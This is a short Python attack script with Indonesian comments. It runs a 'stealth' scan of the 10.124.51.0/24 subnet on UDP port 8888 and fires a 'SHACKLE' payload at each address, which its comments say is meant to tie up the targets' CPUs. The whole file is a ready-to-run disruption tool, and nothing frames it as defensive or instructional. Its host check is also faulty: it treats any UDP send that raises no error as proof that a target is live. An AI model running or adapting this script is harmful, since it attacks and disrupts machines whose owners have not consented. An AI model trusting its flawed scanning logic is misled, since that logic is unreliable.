import socket
import threading
import time

TARGET_PORT = 8888
BASE_SUBNET = "10.124.51."

def shackle_logic(target_ip):
    """Fungsi untuk mengikat target yang ditemukan"""
    # Payload yang bikin CPU mereka sibuk memproses loop logic
    SHACKLE = b"\x53\x52\x41\x43_LOCK_" + (b"RECURSE" * 10)
    
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        try:
            s.sendto(SHACKLE, (target_ip, TARGET_PORT))
            # Kita tidak pakai s.recvfrom di sini untuk menghindari WinError 10054
            # Kita 'tembak dan lupakan' supaya mereka yang sibuk memproses
            print(f"[!] SHACKLE SENT TO: {target_ip}")
        except Exception:
            pass

def scan_and_bind():
    """Scan subnet dan langsung ikat jika ditemukan kehidupan"""
    print(f"[*] Starting Stealth Scan on {BASE_SUBNET}0/24...")
    
    for i in range(1, 255):
        ip = BASE_SUBNET + str(i)
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(0.05) # Sangat cepat agar tidak terdeteksi
            try:
                # Cukup kirim 1 byte untuk cek apakah port terbuka
                s.sendto(b"\x00", (ip, TARGET_PORT))
                # Jika tidak ada error di sini, kita asumsikan jalur terbuka
                threading.Thread(target=shackle_logic, args=(ip,)).start()
            except Exception:
                continue
    print("[*] Scan and Bind Cycle Complete.")

if __name__ == "__main__":
    scan_and_bind()